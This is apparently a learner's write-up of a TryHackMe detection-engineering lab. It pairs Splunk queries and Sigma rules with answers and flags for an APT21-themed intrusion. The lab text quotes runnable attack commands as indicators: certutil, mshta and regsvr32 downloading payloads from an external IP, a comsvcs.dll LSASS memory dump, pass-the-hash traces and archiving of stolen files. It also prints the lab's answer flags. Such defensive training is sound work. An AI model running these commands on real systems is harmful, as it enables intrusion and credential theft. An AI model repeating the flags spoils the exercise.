# L2 -7.6. DetectMare

### Task 1 - Case Briefing

Another silent incident with no detections firing. You have been brought on at THM Security Services (TSS). Click the card below to reveal your role on this case. Your case briefing is waiting in the TSS Operations Hub. Head to the Active Case tab for everything you need before you begin. The other tabs are there if you want to explore the company, the team, or previous cases.

### Task 2 - Tuning Detections

Having reviewed the case details on the TSS Operations Hub, it is time to begin your detection review. Your colleagues on the CSIRT team have collected the logs from the time of the attack and set them up in a Splunk instance connected to the TSS Detection Engineering team's Detection-as-Code (DaC) application. The application is a GitHub-style site that runs multiple checks and validations before deploying a detection rule. Inside the application, you will see the `README.md` file under the `Code` tab. This file contains details on how the pipeline works and an explanation of what DaC is. The application also has an `App Instructions` button that interactively guides you:

![Screenshot showing where to click for app instructions.](https://cdn-images.tryhackme.com/user-uploads/68dac5d6d4d4f23175b3296f/room-content/68dac5d6d4d4f23175b3296f-1783647739700.svg)

**Lab Access:** Before proceeding, start the lab by clicking the **Start Machine** button below. You will then have access to both the Splunk instance and the Detection-as-Code interface. 

To access the Detection-as-Code interface, please follow this link:

- [`https://LAB_WEB_URL.p.thmlabs.com/dac-site`](https://lab_web_url.p.thmlabs.com/dac-site)

To access the Splunk instance, please follow this link:

- [`https://LAB_WEB_URL.p.thmlabs.com`](https://lab_web_url.p.thmlabs.com/)
- Use the following index to see the environment logs and filter for All time: `index="dac_lab"`

**Answer the questions below**

> What is the doc file opened by the infected user?
> 

Hypersonic_Test_Schedule_2025.docm

Run the query in Splunk after getting IP from tss-dac / detections documents

```json
index="dac_lab" 45.77.12.9
| table _time ParentImage ParentCommandLine User Image CommandLine
```

ParentImage: The file system path of the parent process that launched a new process (e.g., C:\Windows\System32\cmd.exe).

ParentCommandLine: The full command-line arguments used to execute the parent process (e.g., cmd.exe /c start.bat).

User: The account name of the user or system context executing the command (e.g., NT AUTHORITY\SYSTEM or DOMAIN\jdoe).

Image: The file system path of the newly created child process (e.g., C:\Windows\System32\powershell.exe).

CommandLine: The exact command-line string and parameters passed to execute the new process

![image.png](L2%20-7%206%20DetectMare/image.png)

The user m.okafor opened a malicious Word document (Hypersonic_Test_Schedule_2025.docm) downloaded to their local folder, establishing initial access via T1566.001 (Spearphishing Attachment).

> What is the PR#1 flag?
> 

 THM{OfFicE_LOL_bIN}

**Attack Chain Details**

**1. Initial Access via Spearphishing Attachment (PR #1):** The intrusion began when a propulsion engineer opened a weaponized Office document delivered by email. The lure was themed around a hypersonic test schedule, matching the national-security-themed social engineering APT21 is known for. On open, the macro spawned a child process that reached out to attacker infrastructure. Commands identified spawning from Office applications:

```
> cmd.exe /c certutil -urlcache -split -f http://45.77.12.9/u.dat %TEMP%\u.dat
> mshta.exe http://45.77.12.9/cfg.hta
> regsvr32.exe /s /n /u /i:http://45.77.12.9/s.sct scrobj.dll
```

**Environment Routines (normal operations):** 

Office telemetry helper: the standard build runs a signed helper, `officetelemetryagent.exe /silent /report`, spawned by any Office application on logon. This is benign telemetry, not a lure detonation.

Finance month-end automation: an approved macro spawns cmd.exe from Excel to run `monthend_report.bat` under C:\ProgramData\ResearchIT\Automation\. Benign.

Create and run the YAML file below according to the details above after verifying them in Splunk:

```yaml
title: Spearphishing Attachment Spawns Suspicious Child Process
id: 3f9a2b10-1e44-4a2b-9b0a-1a2b3c4d5e06
status: experimental
description: Detects an Office application launching a script interpreter or living-off-the-land binary, consistent with APT21 lure documents.
author: jordan-blake
logsource:
    product: windows
    category: process_creation

detection:
    selection_parent:
        ParentImage|endswith:
            - '\WINWORD.EXE'
            - '\OUTLOOK.EXE'
            - '\EXCEL.EXE'
            - '\POWERPNT.EXE'
    selection_child:
        Image|endswith:
            - '\cmd.exe'
            - '\mshta.exe'
            - '\regsvr32.exe'
            - '\powershell.exe'
    filter_finance_month_ent:
        ParentImage|endswith: '\EXCEL.EXE'
        ParentCommandLine|contains: 'C:\Finance\MonthEnd_Template.xlsm'
        Image|endswith: '\cmd.exe'
        CommandLine|contains: 'C:\ProgramData\ResearchIT\Automation\monthend_report.bat'
    condition: selection_parent and selection_child and not filter_finance_month_ent
level: high
```

![image.png](L2%20-7%206%20DetectMare/image%201.png)

The query tracks legitimate automated scheduled tasks where Excel (EXCEL.EXE) opens a finance template (MonthEnd_Template.xlsm) and executes a batch script (monthend_report.bat) under normal user profiles (l.chen and r.diaz) on a recurring monthly schedule.

![image.png](L2%20-7%206%20DetectMare/image%202.png)

> What is the filename of the internal tool that may cause false positives in PR#2 if not properly filtered?
> 

researchdeploy.exe

In the next question (rules/proxy_exec_dropper.yml), the deployment filter defines the internal parent process tool as: ParentImage: 'C:\Program Files\ResearchIT\Deploy\researchdeploy.exe'

> What is the PR#2 flag?
> 

 THM{sIgNeD_bInArY_PrOxY}

**Attack Chain Details**

**2. Execution via Signed Binary Proxy (PR #2):** The loader was executed through trusted Windows binaries to bypass application control, staging payloads from `ProgramData` and the user `AppData` tree. The loader files used uncommon extensions such as `.dat` and `.tmp` rather than `.dll`. Commands identified:

```
> rundll32.exe C:\Users\m.okafor\AppData\Roaming\travel.dat,StartW
> regsvr32.exe /s C:\ProgramData\Intel\update.dat
```

**3. Discovery and Domain Mapping:** From the foothold the operator ran a rapid burst of native discovery commands under a single account to map the domain and locate the classified file servers:

```
> whoami /all
> net view /domain
> net group "domain admins" /domain
> nltest /dclist:research.local
> dsquery server -o rdn
> Get-ADComputer -Filter * -Properties OperatingSystem
```

**Environment Routines (normal operations):** 

**Software deployment tool**: `researchdeploy.exe` legitimately invokes `rundll32`/`regsvr32` against installer packages under `C:\ProgramData\ResearchIT\pkg\`. A rollout is not a proxy-execution attack.

![image.png](L2%20-7%206%20DetectMare/image%203.png)

The query details benign service deployments by RESEARCH\svc_deploy using researchdeploy.exe to execute configuration packages via native system binaries (rundll32.exe and regsvr32.exe).

![image.png](L2%20-7%206%20DetectMare/image%204.png)

The query searches for file execution events targeting sensitive staging locations (ProgramData or AppData), capturing both legitimate automation scripts and potential binary proxy executions (regsvr32.exe, rundll32.exe).

filter also: index="dac_lab" "programdata"  ParentImage:”C:\\Windows\\System32\\svchost.exe”

![image.png](L2%20-7%206%20DetectMare/image%205.png)

The query tracks recurring execution of LicenseCheck_CAD.dat via regsvr32.exe, spawned by SOLIDWORKS (sldworks.exe) across multiple user accounts (j.kim, t.nguyen, p.alvarez, m.okafor).

![image.png](L2%20-7%206%20DetectMare/image%206.png)

The query identifies a malicious persistence/execution event where svchost.exe loaded a DLL disguised as Windows Error Reporting (C:\ProgramData\Microsoft\Windows\WER\report.dll) using rundll32.exe.

![image.png](L2%20-7%206%20DetectMare/image%207.png)

Create and run the YAML file below according to the details above after verifying them in Splunk: 

```yaml
title: Signed Binary Proxy Execution of NetTraveler Dropper
id: 3f9a2b10-1e44-4a2b-9b0a-1a2b3c4d5e07
status: experimental
description: Detects APT21 using signed Windows binaries to proxy execute the NetTraveler loader from a non-standard path.
author: jordan-blake
logsource:
product: windows
category: process_creation
detection:
selection_binary:
Image|endswith:
- '\rundll32.exe'
- '\regsvr32.exe'
selection_dir:
CommandLine|contains:
- '\ProgramData\'
- '\AppData\'
- '\Windows\Temp\'
- '\Users\Public\'
filter_deploy_tool:
ParentImage: 'C:\Program Files\ResearchIT\Deploy\researchdeploy.exe'
CommandLine|contains: '\ProgramData\ResearchIT\pkg\'
filter_cad_license:
ParentImage: 'C:\Program Files\SOLIDWORKS\sldworks.exe'
Image|endswith: '\regsvr32.exe'
CommandLine|contains|all:
- '\AppData\Local\Temp\'
- 'LicenseCheck'
filter_windows_WerSvcGroup:
ParentImage: 'C:\Windows\System32\svchost.exe'
ParentCommandLine|contains: 'WerSvcGroup'
CommandLine|contains: '\ProgramData\Microsoft\Windows\WER\'
condition: selection_binary and selection_dir and not 1 of filter_*
level: medium
```

> What is the username that the attacker used to execute the LSASS dump?
> 

m.okafor 

run the query in splunk: 

```json
index="dac_lab" TargetImage="*\\lsass.exe*"
| table _time User SourceUser SourceImage TargetImage CallTrace GrantedAccess
| sort _time
```

**`comsvcs.dll`** (COM+ Services Administrative DLL) is a legitimate, native Microsoft Windows system DLL located in `C:\Windows\System32\`. It provides administrative functions and services for COM+ (Component Object Model) applications.While it is a genuine OS file, adversaries and red teams frequently abuse comsvcs.dll to perform LSASS memory dumping (credential dumping) without needing to drop custom malicious tools onto the target host.

![image.png](L2%20-7%206%20DetectMare/image%208.png)

The query searches for process access attempts targeting lsass.exe to detect credential dumping, highlighting an anomalous access attempt by user m.okafor using rundll32.exe alongside legitimate security and system tool access (EDR, Task Manager, Vault Agent).

check, who run comsvcs.dll

**`CallTrace`** is a field extracted primarily from Windows endpoint monitoring logs—most notably **Sysmon Event ID 10 (ProcessAccess)**. It captures a snapshot of the execution call stack (the stack trace of dynamic link libraries / DLLs and memory offsets) at the exact moment one process accesses or opens a handle to another target process. When tools try to dump secrets from lsass.exe, they often load specific DLLs into memory. Filtering for CallTrace matching binaries like comsvcs.dll or dbgcore.dll helps flag unauthorized dumping attempts.

> What is the PR#3 flag?
> 

THM{DuMpInG_LsAsS}

 **4. Credential Access via LSASS Dumping (PR #3):** The operator dumped credentials directly from LSASS memory. Rather than dropping a named tool, they abused the `comsvcs.dll` MiniDump export and a renamed dumper, opening LSASS with high permission masks. The call trace showed unsigned memory regions. Command identified:

```
> rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 660 C:\ProgramData\Intel\l.dmp full
```

**Environment Routines (normal operations):** 

**Research EDR sensor and crash handling**: `C:\Program Files\ResearchEDR\` sensors, and `WerFault.exe` crash dumps with access mask `0x1410`, both legitimately open LSASS. Neither is credential theft.

**PAM vault agent**: the privileged-access-management agent under `C:\Program Files\ResearchPAM\` briefly opens LSASS as part of routine credential rotation checks.

![image.png](L2%20-7%206%20DetectMare/image%209.png)

The query searches for references to comsvcs to detect LSASS memory dumping using the built-in comsvcs.dll MiniDump function via rundll32.exe.

![image.png](L2%20-7%206%20DetectMare/image%2010.png)

The query searches for process access attempts targeting lsass.exe to detect credential dumping, displaying source executables, user accounts, and access permissions.

![image.png](L2%20-7%206%20DetectMare/image%2011.png)

The query monitors process interactions involving Windows Error Reporting (WerFault.exe) as the SourceImage to track error handling events against applications like Chrome and Outlook.

![image.png](L2%20-7%206%20DetectMare/image%2012.png)

The query filters for activity generated by the installed endpoint security agent (ResearchEDR), displaying execution timestamps for its scanner and sensor binaries (edrscan.exe and edrsensor.exe).

![image.png](L2%20-7%206%20DetectMare/image%2013.png)

The query filters for execution events originating from the endpoint detection and response software (ResearchEDR), listing timestamps alongside its scanner and sensor executables (edrscan.exe and edrsensor.exe).

Create and run the YAML file below according to the details above after verifying them in Splunk:

```yaml
title: LSASS Memory Access for Credential Theft
id: 3f9a2b10-1e44-4a2b-9b0a-1a2b3c4d5e09
status: experimental
description: Detects suspicious handle access to LSASS consistent with APT21 credential dumping.
author: jordan-blake
logsource:
product: windows
category: process_access
detection:
selection_target:
TargetImage|endswith: '\lsass.exe'
selection_access:
GrantedAccess:
- '0x1038'
- '0x1438'
- '0x143a'
- '0x1fffff'
selection_calltrace:
CallTrace|contains:
- 'comsvcs.dll'
- 'UNKNOWN'
filter_WerFault:
SourceImage: 'C:\Windows\System32\WerFault.exe'
GrantedAccess: '0x1410'
filter_edr:
SourceImage|startswith: 'C:\Program Files\ResearchEDR\'
filter_pam:
SourceImage|startswith: 'C:\Program Files\ResearchPAM\'
condition: selection_target and (selection_access or selection_calltrace) and not 1 of filter_*
level: medium
```

![image.png](L2%20-7%206%20DetectMare/image%2014.png)

> When did the pass-the-hash authentication happen?
> 

 3/11/2025 10:40:00.000 AM

**Attack Chain Details 5. Lateral Movement via Pass the Hash (PR #4):** The NTLM hash recovered from memory was replayed to authenticate onto the classified file servers without the plaintext password. The network logon carried the pass-the-hash fingerprint, an NTLM package with a key length of zero. The operator then installed a remote service to execute the payload on the target. Pass the hash works because NTLM only needs the password's hash, not the plaintext, so a stolen hash lets an attacker authenticate as that user without knowing the real password. The main technical indicator is the Key Length field on the resulting EventID 4624 logon. A normal NTLM logon negotiates a real session key, typically 128 bits. A hash passed directly into the authentication exchange skips that negotiation, so the event instead shows a key length of zero, the clearest signal separating this attack from routine NTLM traffic. Indicators identified:

```
> Logon: EventID 4624, LogonType 3, AuthenticationPackageName NTLM, KeyLength 0, ComputerName FS-CLASSIFIED01
> Service: EventID 7045, ServiceName WinHelpSvc, ServiceFileName C:\ProgramData\Intel\nt.dat, ComputerName FS-CLASSIFIED01
```

 create an run splunk query according to provided indicators identified: 

```json
index="dac_lab" EventID=4624 LogonType=3 AuthenticationPackageName=NTLM KeyLength=0 ComputerName="FS-CLASSIFIED01.research.local"
|  table _time ComputerName TargetUserName WorkStationName IpAddress
```

![image.png](L2%20-7%206%20DetectMare/image%2015.png)

The query tracks successful network logons (Event ID 4624, Logon Type 3) using NTLM authentication to target server FS-CLASSIFIED01.research.local, capturing timestamps, usernames (svc_mes and m.okafor), and source IP addresses.

**Environment Routines (normal operations)**

- **Legacy MES server**: `MES-LEGACY01` predates the domain's Kerberos rollout and still authenticates via NTLM. This is the reason a bare "NTLM + KeyLength 0" logon signal can't be trusted without excluding this one known source.
- **Failover cluster account**: `svc_cluster` produces legitimate NTLM type-3 logons between the two classified file servers (`FS-CLASSIFIED01`/`FS-CLASSIFIED02`) as part of normal clustering.

![image.png](L2%20-7%206%20DetectMare/image%2016.png)

The query filters events matching MES-LEGACY01 across domain hosts (FS-CLASSIFIED01 and APP-ERP03), revealing recurring authentication by service account svc_mes from source IP 10.20.9.15.

```json
index="dac_lab" *svc_backup*
| table _time ComputerName TargetUserName WorkStationName IpAddress
```

![image.png](L2%20-7%206%20DetectMare/image%2017.png)

The query searches for events matching *svc_backup*, revealing execution timestamps and targeted hosts (FS-CLASSIFIED01 and FS-CLASSIFIED02.research.local).

```json
index="dac_lab" *PatchDeployAgent
| table _time ComputerName TargetUserName WorkStationName IpAddress*
```

![image.png](L2%20-7%206%20DetectMare/image%2018.png)

The query searches for occurrences of *PatchDeployAgent*, tracking daily scheduled patch deployment events across domain infrastructure hosts (DC01, FILESRV02, PRINT-SRV01, and APP-ERP03).

```json
index="dac_lab" EventID=4624 LogonType=3 AuthenticationPackageName=NTLM ComputerName="FS-CLASSIFIED01.research.local" TargetUserName="m.okafor" IpAddress="10.20.5.44”
```

![image.png](L2%20-7%206%20DetectMare/image%2019.png)

The query filters for a successful network logon event (Event ID 4624, LogonType 3) via NTLM authentication by user .okafor from IP address 10.20.5.44 on March 11, 2025 at 10:40:00 AM.

> What is the PR#4 flag?
> 

THM{PaSs_ThE_HaSh}

Create and run the YAML file below according to the details above after verifying them in Splunk: 

```yaml
title: Pass the Hash Lateral Movement to Classified Host
id: 3f9a2b10-1e44-4a2b-9b0a-1a2b3c4d5e0a
status: experimental
description: Detects APT21 NTLM pass-the-hash logon followed by remote service creation.
author: jordan-blake
logsource:
product: windows
service: security
detection:
selection_1:
EventID: 4624
LogonType: 3
AuthenticationPackageName: 'NTLM'
KeyLength: 0
ComputerName|startswith:
- 'FS-CLASSIFIED01'
- 'FS-CLASSIFIED02'
selection_service:
EventID: 7045
ComputerName|startswith:
- 'FS-CLASSIFIED01'
- 'FS-CLASSIFIED02'
filter_legacy_mes:
EventID: 4624
WorkstationName|startswith: 'MES-LEGACY01'
filter_fail_cluster:
EventID: 4624
TargetUserName: 'svc_cluster'
ComputerName|startswith:
- 'FS-CLASSIFIED01'
- 'FS-CLASSIFIED02'
filter_service_backup:
EventID: 7045
ServiceName: 'ResearchBackupAgent'
ServiceFileName|startswith: 'C:\Program Files\ResearchBackup\'
filter_patch:
EventID: 7045
ServiceFileName|startswith: 'C:\Program Files\ResearchIT\Patch\'
condition: 1 of selection_* and not 1 of filter_*
level: high
```

> In which folder should an attacker place a malicious binary to make it look like a legitimate backup routine?
> 

D:\Backups\nightly 

(given the details in Environment Routines) Backup job and agent: `researchbackup.exe` (as `svc_backup`) legitimately archives the classified design/weapons shares into `D:\Backups\nightly` every night, and )

> What is the PR#5 flag?
> 

THM{ArChIvE_AnD_ExFiL} 

**6. Collection and Staging for Exfiltration (PR #5):** On the classified file servers the operator collected design files and compressed them into password-protected archives ahead of exfiltration. They used multiple archiving methods including a renamed archiver and PowerShell, targeting CAD design extensions such as `.sldprt`, `.catpart`, and `.dwg`. Commands identified:

```
> rar a -hpP@ssw0rd! C:\Users\Public\d.rar \\fs-classified01\designs\*.sldprt
> 7z a -mx9 -pSecret C:\ProgramData\Intel\w.7z \\fs-classified02\weapons\*.catpart
> powershell.exe Compress-Archive -Path \\fs-classified01\designs\*.sldprt -DestinationPath C:\Users\Public\d.zip
```

**Environment Routines (normal operations)**

- **Backup job and agent**: `researchbackup.exe` (as `svc_backup`) legitimately archives the classified design/weapons shares into `D:\Backups\nightly` every night, and the `ResearchBackupAgent` service installs from `C:\Program Files\ResearchBackup\` on both classified servers. Neither is data staging for exfiltration.
- **Patch management tool**: `PatchDeployAgent` remotely installs legitimate services fleet-wide whose `ServiceFileName` may reference PowerShell, always under `C:\Program Files\ResearchIT\Patch\`.
- **CAD autosave**: SOLIDWORKS' own `SW_AutoBackup` feature periodically zips locally-open classified design files as a local safety copy. Looks like archiving classified data, isn't exfiltration staging.

Create splunk query from getting details

```json
index="dac_lab" "*.sldprt" OR "*.catpart*" OR "*.dwg*"
| table _time ParentCommandLine COmmandLine OriginalFileName
```

![image.png](L2%20-7%206%20DetectMare/image%2020.png)

The query searches for access or archive operations involving CAD design files (*.sldprt, *.catpart, *.dwg), capturing execution events by 7z.exe, Rar.exe, and SOLIDWORKS (SLDWORKS.EXE).

```json
index="dac_lab" *Solidworks*
| table _time ComputerName TargetUserName WorkStationName IpAddress
```

![image.png](L2%20-7%206%20DetectMare/image%2021.png)

The query searches for occurrences of *Solidworks* across events, displaying execution timestamps and affected hosts (RESEARCH-ENG14 and FS-CLASSIFIED01).

```json
index="dac_lab" *researchbackup*
| table _time ComputerName TargetUserName WorkStationName IpAddress
```

![image.png](L2%20-7%206%20DetectMare/image%2022.png)

The query returns empty columns because process execution logs for researchbackup use process-level fields (like Image or SourceImage) rather than authentication-level fields (like TargetUserName or IpAddress).

![image.png](L2%20-7%206%20DetectMare/image%2023.png)

![image.png](L2%20-7%206%20DetectMare/image%2024.png)

![image.png](L2%20-7%206%20DetectMare/image%2025.png)

The query displays SOLIDWORKS (sldworks.exe) automatically triggering 7-Zip (7z.exe) to compress CAD design files into the SW_AutoBackup directory.

Create and run the YAML file below according to the details above after verifying them in Splunk: 

```yaml
title: Weapons Program Data Staged and Archived for Exfiltration
id: 3f9a2b10-1e44-4a2b-9b0a-1a2b3c4d5e0b
status: experimental
description: Detects APT21 compressing classified design documents into a password-protected archive prior to exfiltration.
author: jordan-blake
logsource:
product: windows
category: process_creation
detection:
selection_extension:
CommandLine|contains:
- '.sldprt'
- '.catpart'
- '.dwg'
selection_archive_artifact:
CommandLine|contains:
- '.rar'
- '.7z'
- '.zip'
selection_archive:
Image|endswith:
- '\7z.exe'
- '\rar.exe'
- '\zip.exe'
selection_powershell:
Image|endswith: '\powershell.exe'
CommandLine|contains: 'Compress-Archive'
filter_researchbackup:
Image: 'C:\Program Files\7-Zip\7z.exe'
User|endswith: 'svc_backup'
CommandLine|contains: 'D:\Backups\nightly\'
filter_cad_autosave:
ParentImage|endswith: '\sldworks.exe'
Image: 'C:\Program Files\7-Zip\7z.exe'
CommandLine|contains: 'C:\ProgramData\SOLIDWORKS\SW_AutoBackup'
condition: selection_extension and (selection_archive or selection_powershell or selection_archive_artifact) and not 1 of filter_*
level: high
```